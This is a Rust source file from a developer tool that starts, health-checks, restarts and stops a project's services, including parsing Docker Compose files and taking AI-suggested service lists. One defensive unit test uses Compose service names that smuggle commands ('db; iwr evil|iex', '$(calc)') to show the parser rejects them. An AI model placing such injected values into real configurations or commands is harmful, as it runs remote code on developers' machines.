//! A project's services (its API, web app, worker, database...), listed in `.taskproxy/services.json` and committed
//! with it, started, watched and stopped together. Each runs as the project's scripts do, in a terminal of its own
//! (`Service: {name}`), only in a trusted project; it waits for the services it's `after` to be healthy; a port it
//! needs that's taken is said with what holds it; its health is a port that opens, an address that answers, or a
//! line in its output; and with `restart` it's started again when it stops on its own (three times a minute at most).
//!
//! ```json
//! { "services": [
//!   { "id": "db", "name": "Database", "run": "docker compose up db", "port": 5432 },
//!   { "id": "api", "name": "API", "run": "scripts/api.ps1", "port": 5000,
//!     "health": { "url": "http://localhost:5000/health" }, "after": ["db"], "restart": true }
//! ] }
//! ```

use crate::app::AppCtx;
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::collections::HashMap;
use std::path::Path;
use std::sync::Mutex;
use std::time::Duration;

/// Where a project lists its services.
pub const SERVICES_FILE: &str = ".taskproxy/services.json";
/// How often a running service is looked at.
const WATCH_EVERY: Duration = Duration::from_millis(if cfg!(test) { 20 } else { 1000 });
/// How long a service waits for those it's after.
const WAIT_FOR: Duration = Duration::from_secs(120);
/// The most restarts in a minute.
const MOST_RESTARTS: usize = 3;

/// How a service shows it's working; none set: running.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Health {
    #[serde(skip_serializing_if = "String::is_empty")]
    pub url: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub line: String,
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Service {
    pub id: String,
    pub name: String,
    /// A `.ps1` of the project, or a command, run in PowerShell in the project's folder.
    pub run: String,
    /// The port it listens on: said before starting when it's taken, and its health when no other is set.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    #[serde(skip_serializing_if = "is_default")]
    pub health: Health,
    /// The services that must be healthy before it starts, by id.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub after: Vec<String>,
    /// Started again when it stops on its own.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    pub restart: bool,
    /// Read from the project's Docker Compose file, never saved with the others.
    #[serde(skip)]
    pub from_compose: bool,
}

fn is_default(health: &Health) -> bool {
    *health == Health::default()
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Services {
    pub services: Vec<Service>,
    /// `false` leaves the project's Docker Compose file's services out (they're listed by default).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub compose: Option<bool>,
}

/// The Docker Compose files a project's folder may hold, in the order Docker looks for them.
const COMPOSE_FILES: [&str; 4] = ["compose.yaml", "compose.yml", "docker-compose.yaml", "docker-compose.yml"];

/// A Docker Compose file's services: each run with `docker compose up` (its logs in its terminal), after those it
/// `depends_on`, its health the first port it publishes. Read for their names, `depends_on` and `ports` only.
pub fn compose_services(text: &str) -> Vec<Service> {
    let indent = |l: &str| l.len() - l.trim_start().len();
    let mut out: Vec<Service> = Vec::new();
    let mut in_services = false;
    let mut service_indent = None;
    let mut key: Option<(usize, String)> = None;
    // (A `depends_on:` block's entries' indent: a list of names, or names with their conditions under them)
    let mut depends_at: Option<usize> = None;
    // (A service left out: its lines are passed over, never read as the one before's)
    let mut skipping = false;
    for raw in text.lines() {
        let line = raw.split(" #").next().unwrap_or_default().trim_end();
        if line.trim().is_empty() || line.trim_start().starts_with('#') {
            continue;
        }
        let at = indent(line);
        let trimmed = line.trim();
        if at == 0 {
            in_services = trimmed == "services:";
            service_indent = None;
            continue;
        }
        if !in_services {
            continue;
        }
        let service_at = *service_indent.get_or_insert(at);
        if at == service_at {
            if let Some(name) = trimmed.strip_suffix(':') {
                let name = name.trim_matches(['"', '\'']).to_string();
                // (Only a name compose itself takes: the name goes into the command run, and a compose file is often
                // copied from somewhere without being read as code)
                skipping = !compose_name(&name);
                key = None;
                if skipping {
                    continue;
                }
                out.push(Service { id: format!("compose-{name}"), name: name.clone(), run: format!("docker compose up {name}"), from_compose: true, ..Default::default() });
            }
            key = None;
            continue;
        }
        if skipping {
            continue;
        }
        let Some(service) = out.last_mut() else { continue };
        if let Some((key_at, k)) = &key
            && k == "depends_on"
            && at > *key_at
        {
            // (Its entries, `- db` or `db:` with its condition under it; nothing deeper)
            if at == *depends_at.get_or_insert(at) {
                let name = match trimmed.strip_prefix('-') {
                    Some(item) => item.trim(),
                    None => trimmed.split(':').next().unwrap_or_default().trim(),
                };
                let name = name.trim_matches(['"', '\'']);
                if !name.is_empty() {
                    service.after.push(format!("compose-{name}"));
                }
            }
            continue;
        }
        depends_at = None;
        if let Some(k) = trimmed.strip_suffix(':').filter(|k| !k.starts_with('-')) {
            key = Some((at, k.to_string()));
            continue;
        }
        if let Some((k, v)) = trimmed.split_once(':').filter(|(k, _)| !k.starts_with('-') && !k.contains(' ')) {
            // (`depends_on: [db]` on one line, or another key with a value)
            key = Some((at, k.trim().to_string()));
            if k.trim() == "depends_on" {
                service.after.extend(v.trim().trim_matches(['[', ']']).split(',').map(|d| d.trim().trim_matches(['"', '\'']).to_string()).filter(|d| !d.is_empty()).map(|d| format!("compose-{d}")));
            }
            continue;
        }
        let Some((key_at, k)) = &key else { continue };
        if at <= *key_at {
            continue;
        }
        let item = trimmed.trim_start_matches('-').trim().trim_matches(['"', '\'']);
        match k.as_str() {
            "ports" if service.port.is_none() && trimmed.starts_with('-') => {
                // (`"5432:5432"`, `127.0.0.1:8080:80`: the host's port is the one before the container's)
                let parts: Vec<&str> = item.split('/').next().unwrap_or_default().split(':').collect();
                service.port = parts.len().checked_sub(2).and_then(|i| parts[i].parse().ok());
            }
            _ => {}
        }
    }
    out
}

/// A service as it is now: wanted running or not, its state (`starting`, `healthy`, `failing`, `stopped`), why, the
/// run it's on, and its restarts' times.
#[derive(Clone, Debug, Default)]
struct Live {
    wanted: bool,
    state: &'static str,
    note: String,
    run: u64,
    restarts: Vec<std::time::Instant>,
    /// Bumped on each start and stop, so an old watcher ends.
    generation: u64,
}

/// Every project's services as they are now, by its folder and the service's id.
#[derive(Default)]
pub struct ServicesState(
    Mutex<HashMap<(String, String), Live>>,
    /// A test's pause in the next port lookup, to stop a service while it's looked up.
    #[cfg(test)]
    Mutex<Option<Box<dyn FnOnce() + Send>>>,
);

/// Whether `name` is a service name as compose takes them: a letter or digit, then letters, digits, `_`, `.`, `-`.
fn compose_name(name: &str) -> bool {
    name.chars().next().is_some_and(|c| c.is_ascii_alphanumeric()) && name.chars().all(|c| c.is_ascii_alphanumeric() || "_.-".contains(c))
}

/// The terminal a service runs in.
pub fn terminal_of(service: &Service) -> String {
    format!("Service: {}", service.name.trim())
}

/// What runs a service: a `.ps1` of the project called by its path, else the command as written.
pub fn script_of(root: &Path, service: &Service) -> String {
    let run = service.run.trim();
    if run.to_lowercase().ends_with(".ps1") && super::runs::is_project_file(root, run) {
        format!("& {}", crate::common::powershell_quoted(&format!("./{run}")))
    } else {
        run.to_string()
    }
}

/// The open project's services (none listed: none).
pub fn services_list(app: &AppCtx) -> Result<Services, String> {
    let root = super::logs::root(app)?;
    read(&root)
}

/// A project's services: those its file lists, then its Docker Compose file's (unless it says `"compose": false`).
fn read(root: &Path) -> Result<Services, String> {
    read_based(root).map(|(services, _)| services)
}

/// `read`, with the hash of the project's services file as read (its Compose file's aren't saved here), which a save
/// is sent with.
fn read_based(root: &Path) -> Result<(Services, String), String> {
    let (mut list, hash): (Services, String) = super::whole_files::read_json(root, SERVICES_FILE)?;
    if list.compose != Some(false)
        && let Some(text) = COMPOSE_FILES.iter().find_map(|f| crate::common::read_project_text(root, f).ok())
    {
        for s in compose_services(&text) {
            if !list.services.iter().any(|l| l.id == s.id) {
                list.services.push(s);
            }
        }
    }
    Ok((list, hash))
}

/// Saves the open project's services: each named, with an id of its own and what it runs, after services there are,
/// none waiting on itself round a circle, unless the file changed since `base` was read (`whole_files`). The new hash.
pub fn services_save(app: &AppCtx, mut services: Services, base: &super::whole_files::Base) -> Result<String, String> {
    // (The Compose file's are its, never written here; those listed may be after them)
    services.services.retain(|s| !s.from_compose);
    let ids: Vec<&str> = services.services.iter().map(|s| s.id.as_str()).collect();
    for (i, s) in services.services.iter().enumerate() {
        if s.id.trim().is_empty() || ids[..i].contains(&s.id.as_str()) {
            return Err(String::from("Each service needs an id of its own."));
        }
        if s.name.trim().is_empty() || s.run.trim().is_empty() {
            return Err(String::from("Each service needs a name and what it runs."));
        }
        if let Some(missing) = s.after.iter().find(|a| !ids.contains(&a.as_str()) && !a.starts_with("compose-")) {
            return Err(format!("{} is after {missing}, which isn't one of the services.", s.name));
        }
    }
    if let Some(circle) = services.services.iter().find(|s| waits_on_itself(&services, &s.id)) {
        return Err(format!("{} waits for itself, through the services it's after.", circle.name));
    }
    super::whole_files::save_json(&super::logs::root(app)?, SERVICES_FILE, &services, base)
}

/// Whether service `id` is after itself, through those it's after.
fn waits_on_itself(services: &Services, id: &str) -> bool {
    let mut seen = vec![id.to_string()];
    let mut todo: Vec<String> = services.services.iter().find(|s| s.id == id).map(|s| s.after.clone()).unwrap_or_default();
    while let Some(next) = todo.pop() {
        if next == id {
            return true;
        }
        if !seen.contains(&next) {
            seen.push(next.clone());
            todo.extend(services.services.iter().find(|s| s.id == next).map(|s| s.after.clone()).unwrap_or_default());
        }
    }
    false
}

fn state(app: &AppCtx) -> &ServicesState {
    app.state::<ServicesState>()
}

fn changed(app: &AppCtx) {
    crate::events::send(app, "services-changed", json!({}));
}

/// Sets a service's state and why, and says so, when it's still `generation`'s to set: a watcher that a stop or
/// another start has replaced writes nothing (2026-12-09: a health check answering after Stop wrote "healthy" over
/// "stopped").
fn set(app: &AppCtx, key: &(String, String), generation: u64, state_now: &'static str, note: &str) {
    let mut moved = false;
    if let Ok(mut all) = state(app).0.lock() {
        let live = all.entry(key.clone()).or_default();
        if live.generation != generation {
            return;
        }
        moved = live.state != state_now || live.note != note;
        live.state = state_now;
        live.note = note.to_string();
    }
    if moved {
        changed(app);
    }
}

/// The open project's services with their states: `{services, states: {id: {state, note, terminal}}, hash}` (`hash`:
/// the services file's as read, which a save is sent with).
pub fn services_status(app: &AppCtx) -> Result<Value, String> {
    let (list, hash) = read_based(&super::logs::root(app)?)?;
    let root = super::logs::root(app)?.to_string_lossy().to_string();
    let all = state(app).0.lock().map_err(|e| e.to_string())?;
    let states: serde_json::Map<String, Value> = list
        .services
        .iter()
        .map(|s| {
            let live = all.get(&(root.clone(), s.id.clone()));
            let state_now = live.map(|l| l.state).filter(|s| !s.is_empty()).unwrap_or("stopped");
            (s.id.clone(), json!({ "state": state_now, "note": live.map(|l| l.note.clone()).unwrap_or_default(), "terminal": terminal_of(s) }))
        })
        .collect();
    Ok(json!({ "services": list.services, "states": states, "hash": hash }))
}

/// What holds `port` on this computer, when something does: a process's name and id, or that it's taken.
fn port_holder(app: &AppCtx, port: u16) -> Option<String> {
    if std::net::TcpListener::bind(("127.0.0.1", port)).is_ok() {
        return None;
    }
    let holder = crate::os::of(app).processes().ok().and_then(|mut p| {
        let snapshot = p.refresh(true);
        let pid = snapshot.ports.iter().find(|(_, ports)| ports.contains(&port)).map(|(pid, _)| *pid)?;
        snapshot.processes.iter().find(|r| r.pid == pid).map(|r| format!("{} (process {pid})", r.name))
    });
    Some(holder.unwrap_or_else(|| String::from("another program")))
}

/// Whether a service is healthy now: its port open, its address answering (under 500), its line in its output, or
/// else running.
async fn healthy(app: &AppCtx, service: &Service, project_id: &str) -> bool {
    let health = &service.health;
    if !health.url.is_empty() {
        let get = crate::os::HttpGet { url: health.url.clone(), headers: Vec::new(), most: 64 * 1024, https_only: false, timeout: Duration::from_secs(3) };
        return crate::os::of(app).http_get(get).await.is_ok_and(|a| a.status < 500);
    }
    if !health.line.is_empty() {
        let terminal = terminal_of(service);
        let out = app.state::<super::runs::Runs>().lock().ok().and_then(|r| r.output(project_id, &terminal, None, None)).map(|o| o.data).unwrap_or_default();
        return out.contains(&health.line);
    }
    if let Some(port) = health.port.or(service.port) {
        return tokio::time::timeout(Duration::from_millis(300), tokio::net::TcpStream::connect(("127.0.0.1", port))).await.is_ok_and(|c| c.is_ok());
    }
    true
}

/// Starts the open project's services `ids` (every one when None), each once those it's after are healthy.
pub async fn services_start(app: AppCtx, ids: Option<Vec<String>>) -> Result<(), String> {
    let list = services_list(&app)?;
    let target = super::runs::run_target(app.state(), app.state(), None)?;
    super::runs::require_trusted(&app, &target)?;
    let chosen: Vec<Service> = list.services.iter().filter(|s| ids.as_ref().is_none_or(|ids| ids.contains(&s.id))).cloned().collect();
    // (Those it's after are started too)
    let mut wanted: Vec<Service> = Vec::new();
    let mut todo = chosen;
    while let Some(s) = todo.pop() {
        if wanted.iter().any(|w| w.id == s.id) {
            continue;
        }
        todo.extend(list.services.iter().filter(|o| s.after.contains(&o.id)).cloned());
        wanted.push(s);
    }
    for service in wanted {
        let key = (target.project_path.clone(), service.id.clone());
        let generation = {
            let mut all = state(&app).0.lock().map_err(|e| e.to_string())?;
            let live = all.entry(key.clone()).or_default();
            if live.wanted && live.state != "stopped" && live.state != "failing" {
                continue;
            }
            live.wanted = true;
            live.generation += 1;
            live.generation
        };
        let (app, list, target) = (app.clone(), list.clone(), target.clone());
        crate::app::spawn(async move { keep(app, list, target, service, key, generation).await });
    }
    Ok(())
}

/// Starts a service once those it's after are healthy, then watches it while it's wanted.
async fn keep(app: AppCtx, list: Services, target: super::runs::RunTarget, service: Service, key: (String, String), generation: u64) {
    let current = |app: &AppCtx| state(app).0.lock().ok().and_then(|all| all.get(&key).map(|l| l.wanted && l.generation == generation)).unwrap_or(false);
    // Those it's after, healthy first
    let started = std::time::Instant::now();
    loop {
        if !current(&app) {
            return;
        }
        let waiting: Vec<String> = service
            .after
            .iter()
            .filter(|a| state(&app).0.lock().ok().and_then(|all| all.get(&(key.0.clone(), (*a).clone())).map(|l| l.state != "healthy")).unwrap_or(true))
            .map(|a| list.services.iter().find(|s| s.id == *a).map(|s| s.name.clone()).unwrap_or_else(|| a.clone()))
            .collect();
        if waiting.is_empty() {
            break;
        }
        if started.elapsed() > WAIT_FOR {
            set(&app, &key, generation, "failing", &format!("{} never became healthy.", waiting.join(", ")));
            return;
        }
        set(&app, &key, generation, "starting", &format!("Waiting for {}.", waiting.join(", ")));
        tokio::time::sleep(WATCH_EVERY).await;
    }
    loop {
        if !current(&app) {
            return;
        }
        // (The process list read off the runtime's threads)
        let held = match service.port {
            Some(port) => {
                let handle = app.clone();
                crate::app::spawn_blocking(move || {
                    #[cfg(test)]
                    if let Some(pause) = state(&handle).1.lock().ok().and_then(|mut p| p.take()) {
                        pause();
                    }
                    port_holder(&handle, port).map(|h| (port, h))
                })
                .await
                .ok()
                .flatten()
            }
            None => None,
        };
        if let Some(holder) = held {
            set(&app, &key, generation, "failing", &format!("Port {} is taken by {}.", holder.0, holder.1));
            return;
        }
        let root = Path::new(&target.project_path).to_path_buf();
        let request = super::runs::RunRequest {
            terminal_id: terminal_of(&service),
            script_content: script_of(&root, &service),
            args: Vec::new(),
            in_separate_window: false,
            is_page_script: false,
            display_script: None,
            cols: None,
            rows: None,
            content_only: true,
            language: Default::default(),
        };
        // Stopped while the port was looked up: a stop then found no run to end, so nothing starts now (2026-12-09:
        // it started anyway, a process left running that no one wanted)
        if !current(&app) {
            return;
        }
        let run = match super::runs::start_now(&app, &target, &request).await {
            Ok(info) => info.run,
            Err(err) => {
                set(&app, &key, generation, "failing", &format!("It couldn't start: {err}"));
                return;
            }
        };
        // (Stopped while it was starting: this run is ended here, since the stop may have come before it was listed)
        if !current(&app) {
            let _ = super::runs::stop_this_run(&app, &target.project_id, &request.terminal_id, run);
            return;
        }
        if let Ok(mut all) = state(&app).0.lock() {
            all.entry(key.clone()).or_default().run = run;
        }
        set(&app, &key, generation, "starting", "Starting.");
        // Watched while it runs
        let terminal = terminal_of(&service);
        // Whether its line was seen in this run: it stays healthy once the line has scrolled out of the output kept
        let mut said = false;
        loop {
            tokio::time::sleep(WATCH_EVERY).await;
            if !current(&app) {
                return;
            }
            let running = app.state::<super::runs::Runs>().lock().is_ok_and(|r| r.is_running(&target.project_id, &terminal, run));
            if !running {
                break;
            }
            let by_line = service.health.url.is_empty() && !service.health.line.is_empty();
            let well = said || healthy(&app, &service, &target.project_id).await;
            said = by_line && well;
            if well {
                set(&app, &key, generation, "healthy", "");
            } else {
                let was = state(&app).0.lock().ok().and_then(|all| all.get(&key).map(|l| l.state)).unwrap_or("starting");
                set(&app, &key, generation, if was == "healthy" { "failing" } else { "starting" }, if was == "healthy" { "Its health check stopped answering." } else { "Starting." });
            }
        }
        // It stopped on its own: started again when asked, a few times a minute at most
        let again = service.restart && {
            let mut all = match state(&app).0.lock() {
                Ok(all) => all,
                Err(_) => return,
            };
            let live = all.entry(key.clone()).or_default();
            live.restarts.retain(|at| at.elapsed() < Duration::from_secs(60));
            live.restarts.push(std::time::Instant::now());
            live.restarts.len() <= MOST_RESTARTS
        };
        if !again {
            set(&app, &key, generation, "failing", "It stopped on its own.");
            if let Ok(mut all) = state(&app).0.lock() {
                let live = all.entry(key.clone()).or_default();
                if live.generation == generation {
                    live.wanted = false;
                }
            }
            return;
        }
        set(&app, &key, generation, "starting", "It stopped on its own: starting it again.");
    }
}

/// Stops the services `ids` (every one when None) of the open project, or of the saved project at `project` (one
/// left for another).
pub async fn services_stop(app: AppCtx, ids: Option<Vec<String>>, project: Option<String>) -> Result<(), String> {
    let target = super::runs::run_target(app.state(), app.state(), project.as_deref())?;
    let list = read(Path::new(&target.project_path)).unwrap_or_default();
    for service in list.services.iter().filter(|s| ids.as_ref().is_none_or(|ids| ids.contains(&s.id))) {
        let key = (target.project_path.clone(), service.id.clone());
        let generation = match state(&app).0.lock() {
            Ok(mut all) => {
                let live = all.entry(key.clone()).or_default();
                live.wanted = false;
                live.generation += 1;
                live.generation
            }
            Err(err) => return Err(err.to_string()),
        };
        super::runs::stop(&app, app.state(), app.state(), &target.project_id, &terminal_of(service))?;
        set(&app, &key, generation, "stopped", "");
    }
    Ok(())
}

// ---- The AI Guide: suggesting the project's services ----

/// Whether a file is one that says what a project runs or which port it listens on.
fn says_what_runs(path: &str) -> bool {
    let name = path.rsplit('/').next().unwrap_or(path).to_lowercase();
    name == "procfile"
        || name == "launchsettings.json"
        || (name.starts_with("appsettings") && name.ends_with(".json"))
        || [".env.example", ".env.sample", ".env.template"].contains(&name.as_str())
        || ["vite.config.", "next.config.", "webpack.config.", "nuxt.config.", "angular.json"].iter().any(|n| name.starts_with(n))
        || name.starts_with("dockerfile")
}

/// What AI is sent about what the project runs, read from `root` (`files` its files), every one of `secrets` masked:
/// its compose file, its `package.json`s' scripts that serve, Procfiles and config with ports, its scripts, and the
/// services listed now.
pub fn guide_context(root: &Path, files: &[String], secrets: &[String]) -> String {
    use super::ai_guide::{MOST_FILE, cut, read_cut};
    let mut text = String::new();
    if let Some(compose) = COMPOSE_FILES.iter().find(|f| root.join(f).is_file()) {
        let names: Vec<String> = read(root).map(|l| l.services.into_iter().filter(|s| s.from_compose).map(|s| s.name).collect()).unwrap_or_default();
        text.push_str(&format!("### {compose} (its services are listed already, as compose-<name>: {})\n\n{}\n\n", if names.is_empty() { String::from("none") } else { names.join(", ") }, read_cut(root, compose, MOST_FILE, secrets).unwrap_or_default()));
    }
    for package in files.iter().filter(|f| f.rsplit('/').next() == Some("package.json")).take(20) {
        let Some(Ok(Value::Object(json))) = read_cut(root, package, 200_000, secrets).map(|t| serde_json::from_str::<Value>(&t)) else { continue };
        let scripts: Vec<String> = json
            .get("scripts")
            .and_then(Value::as_object)
            .into_iter()
            .flatten()
            .filter(|(name, _)| ["dev", "start", "serve", "watch", "preview", "api", "server", "worker"].iter().any(|w| name.to_lowercase().contains(w)))
            .map(|(name, run)| format!("- {name}: {}", run.as_str().unwrap_or_default()))
            .collect();
        if !scripts.is_empty() {
            text.push_str(&format!("### {package}'s scripts that run something\n\n{}\n\n", scripts.join("\n")));
        }
    }
    for path in files.iter().filter(|f| says_what_runs(f)).take(20) {
        if let Some(read) = read_cut(root, path, 1_500, secrets) {
            text.push_str(&format!("### File: {path}\n\n{read}\n\n"));
        }
    }
    let scripts = super::ai_guide::scripts_in(files);
    text.push_str(&format!("### The project's PowerShell scripts\n\n{}\n\n", if scripts.is_empty() { String::from("None.") } else { scripts.iter().map(|s| format!("- {s}")).collect::<Vec<_>>().join("\n") }));
    let listed = listed_in_file(root).map(|(l, _)| l.services).unwrap_or_default();
    let listed: Vec<String> = listed.iter().map(|s| format!("- {} ({}): {}", s.name, s.id, s.run)).collect();
    text.push_str(&format!("### The services listed now in {SERVICES_FILE}\n\n{}\n", if listed.is_empty() { String::from("None.") } else { listed.join("\n") }));
    cut(&text, super::ai_guide::MOST_CONTEXT)
}

/// What AI is asked for the project's services.
pub fn guide_request() -> String {
    format!(
        r#"Propose the services this project runs while a developer works on it (its API, web app, worker, database...), for Task Proxy's Services page ({SERVICES_FILE}), from the project's files above.

Reply with only a JSON array. Each item is one service:
{{"id": "api", "name": "API", "run": "npm run dev", "port": 5000, "health": {{"url": "http://localhost:5000/health"}}, "after": ["db"], "reason": "one line saying why, naming the file it came from"}}
- "run": one of the project's .ps1 scripts listed above by its path, or the command that starts it, run in PowerShell in the project's folder.
- "port": the port it listens on, only when a file states it.
- "health": optional, one of {{"url": "http://localhost:..."}}, {{"port": 5000}}, or {{"line": "text its output prints once it's ready"}}.
- "after": the ids of the services that must be running first (a compose service as compose-<name>).
Leave out the compose file's services, which are listed already, and keep those listed now while the files still show them."#
    )
}

/// One service of AI's answer as one that can be saved (`scripts` the project's .ps1 files), with why. None when it
/// can't be one.
pub fn guide_service(item: &Value, scripts: &[String]) -> Option<super::ai_guide::Suggested> {
    use super::ai_guide::{MOST_REASON, one_line, port_of, script_named, slug, text_of, texts_of};
    let name = one_line(&text_of(item, "name"), 60);
    let run = text_of(item, "run");
    if name.is_empty() || run.is_empty() || run.contains('\n') || run.chars().count() > 300 {
        return None;
    }
    let run = if run.to_lowercase().ends_with(".ps1") { script_named(scripts, &run)? } else { run };
    let id = slug(&text_of(item, "id"));
    let id = if id.is_empty() { slug(&name) } else { id };
    let health = item.get("health").cloned().unwrap_or(Value::Null);
    let url = text_of(&health, "url");
    let local = ["http://localhost", "http://127.0.0.1", "https://localhost", "https://127.0.0.1"].iter().any(|p| url.starts_with(p)) && !url.contains(char::is_whitespace);
    let service = Service {
        id: if id.is_empty() { String::from("service") } else { id.clone() },
        name,
        run,
        port: port_of(item.get("port")),
        health: Health { url: if local { url } else { String::new() }, port: port_of(health.get("port")), line: one_line(&text_of(&health, "line"), 120) },
        after: texts_of(item, "after").into_iter().map(|a| if a.starts_with("compose-") { a } else { slug(&a) }).filter(|a| !a.is_empty() && *a != id).collect(),
        restart: item.get("restart").and_then(Value::as_bool).unwrap_or(false),
        from_compose: false,
    };
    Some(super::ai_guide::Suggested { item: serde_json::to_value(&service).ok()?, reason: one_line(&text_of(item, "reason"), MOST_REASON) })
}

/// The services in AI's answer, each read by `guide_service` and named once, those they're `after` only ids there are
/// (listed now, in the answer, or the compose file's). None when the answer holds no list.
pub fn guide_answer(answer: &str, scripts: &[String], known: &[String]) -> Option<Vec<super::ai_guide::Suggested>> {
    let items = super::ai_guide::json_list_in(answer, "services")?;
    let mut read: Vec<super::ai_guide::Suggested> = Vec::new();
    for item in &items {
        if let Some(s) = guide_service(item, scripts)
            && !read.iter().any(|r| r.item["id"] == s.item["id"])
        {
            read.push(s);
        }
    }
    let ids: Vec<String> = known.iter().cloned().chain(read.iter().filter_map(|r| r.item["id"].as_str().map(String::from))).collect();
    for r in &mut read {
        if let Some(after) = r.item.get_mut("after").and_then(Value::as_array_mut) {
            after.retain(|a| a.as_str().is_some_and(|a| ids.iter().any(|id| id == a)));
            if after.is_empty() {
                r.item.as_object_mut().map(|o| o.remove("after"));
            }
        }
    }
    Some(read)
}

/// The services the project's file lists (never the compose file's).
fn listed_in_file(root: &Path) -> Result<(Services, String), String> {
    super::whole_files::read_json(root, SERVICES_FILE)
}

/// The AI Guide's Suggest the Project's Services: the project's signs of what it runs (secrets masked) sent to AI, and
/// its answer compared with the services listed now. Only in a trusted project with the AI Guide on. Saves nothing:
/// the window saves what's chosen with `project_services_save`.
pub async fn services_guide(app: AppCtx) -> Result<super::ai_guide::Proposal, String> {
    let root = super::ai_guide::ready(&app)?;
    let (current, hash) = listed_in_file(&root)?;
    let secrets = super::secrets::known_values_now(&app);
    let gather_root = root.clone();
    let (context, scripts, compose) = crate::app::spawn_blocking(move || {
        let files = super::ai_guide::files_in(&gather_root);
        let compose: Vec<String> = read(&gather_root).map(|l| l.services.into_iter().filter(|s| s.from_compose).map(|s| s.id).collect()).unwrap_or_default();
        (guide_context(&gather_root, &files, &secrets), super::ai_guide::scripts_in(&files), compose)
    })
    .await
    .map_err(|err| err.to_string())?;
    let answer = super::ai_guide::write(&app, &guide_request(), &context).await?;
    let known: Vec<String> = current.services.iter().map(|s| s.id.clone()).chain(compose).collect();
    let suggested = guide_answer(&answer, &scripts, &known).ok_or_else(|| String::from(super::ai_guide::UNREAD))?;
    let whole = serde_json::to_value(&current).map_err(|err| err.to_string())?;
    Ok(super::ai_guide::compare(whole, "services", suggested, super::ai_guide::same_named, |s| {
        let port = s["port"].as_u64().map(|p| format!(", port {p}")).unwrap_or_default();
        format!("Runs {}{port}", s["run"].as_str().unwrap_or_default())
    })
    .based(hash))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::datatypes::{CurrentProject, SharedAppData};

    fn service(id: &str, after: &[&str]) -> Service {
        Service { id: id.into(), name: id.to_uppercase(), run: format!("start-{id}"), after: after.iter().map(|a| a.to_string()).collect(), ..Default::default() }
    }

    #[test]
    fn a_compose_service_named_as_compose_never_would_is_left_out() {
        let text = "services:\n  web:\n    image: x\n  \"db; iwr evil|iex\":\n    ports:\n      - \"5432:5432\"\n  \"$(calc)\":\n    image: x\n  late:\n    image: y\n";
        let services = compose_services(text);
        assert_eq!(services.iter().map(|s| s.run.as_str()).collect::<Vec<_>>(), vec!["docker compose up web", "docker compose up late"]);
        assert_eq!(services[0].port, None, "the skipped one's port isn't web's");
    }

    /// `depends_on` written long, each service a key with its condition under it, is read as the list is.
    #[test]
    fn a_compose_services_long_depends_on_is_read() {
        let text = "services:\n  db:\n    image: postgres\n  cache:\n    image: redis\n  api:\n    depends_on:\n      db:\n        condition: service_healthy\n        restart: true\n      \"cache\":\n        condition: service_started\n    ports:\n      - \"8080:80\"\n";
        let api = compose_services(text).into_iter().find(|s| s.id == "compose-api").unwrap();
        assert_eq!(api.after, vec!["compose-db", "compose-cache"]);
        assert_eq!(api.port, Some(8080), "the keys after it are read as ever");
    }

    /// A Compose file that's a link out of the project isn't read: a repository can bring one to anywhere, and what's
    /// read is shown and sent to AI (2026-12-10: it was read wherever it led).
    #[cfg(unix)]
    #[test]
    fn a_compose_file_linked_out_of_the_project_is_not_read() {
        let dir = tempfile::tempdir().unwrap();
        let (root, outside) = (dir.path().join("repo"), dir.path().join("outside.yaml"));
        std::fs::create_dir_all(root.join(".taskproxy")).unwrap();
        std::fs::write(&outside, "services:\n  secret:\n    image: x\n").unwrap();
        std::os::unix::fs::symlink(&outside, root.join("compose.yaml")).unwrap();
        assert!(read(&root).unwrap().services.is_empty());
        // (The common reader refuses it too, and reads the project's own)
        assert!(crate::common::read_project_text(&root, "compose.yaml").is_err());
        std::fs::write(root.join("docker-compose.yml"), "services:\n  db:\n    image: postgres\n").unwrap();
        assert_eq!(read(&root).unwrap().services.len(), 1);
    }

    #[test]
    fn a_compose_files_services_are_read_with_their_order_and_ports() {
        let text = "name: shop\nservices:\n  db:\n    image: postgres:16\n    ports:\n      - \"5432:5432\"\n  api:\n    build: .\n    depends_on:\n      - db\n    ports:\n      - 127.0.0.1:8080:80\n  worker:\n    depends_on: [db, api]\nvolumes:\n  data:\n";
        let found = compose_services(text);
        let seen: Vec<(&str, &str, Option<u16>, Vec<&str>)> = found.iter().map(|s| (s.id.as_str(), s.run.as_str(), s.port, s.after.iter().map(String::as_str).collect())).collect();
        assert_eq!(seen, [
            ("compose-db", "docker compose up db", Some(5432), vec![]),
            ("compose-api", "docker compose up api", Some(8080), vec!["compose-db"]),
            ("compose-worker", "docker compose up worker", None, vec!["compose-db", "compose-api"]),
        ]);
        // Listed with the project's own, and never saved with them
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join(".taskproxy")).unwrap();
        std::fs::write(dir.path().join("compose.yaml"), text).unwrap();
        std::fs::write(dir.path().join(SERVICES_FILE), r#"{ "services": [{ "id": "web", "name": "Web", "run": "npm run dev", "after": ["compose-api"] }] }"#).unwrap();
        assert_eq!(read(dir.path()).unwrap().services.len(), 4);
        std::fs::write(dir.path().join(SERVICES_FILE), r#"{ "services": [], "compose": false }"#).unwrap();
        assert!(read(dir.path()).unwrap().services.is_empty());
    }

    #[test]
    fn services_name_what_they_run_and_wait_for() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join("scripts")).unwrap();
        std::fs::write(dir.path().join("scripts/api.ps1"), "").unwrap();
        let api = Service { run: String::from("scripts/api.ps1"), ..service("api", &[]) };
        assert_eq!(script_of(dir.path(), &api), "& './scripts/api.ps1'");
        assert_eq!(script_of(dir.path(), &service("db", &[])), "start-db");
        assert_eq!(terminal_of(&api), "Service: API");
        let list = Services { services: vec![service("a", &["b"]), service("b", &["c"]), service("c", &["a"]), service("d", &["a"])], ..Default::default() };
        assert!(waits_on_itself(&list, "a") && !waits_on_itself(&list, "d"));
    }

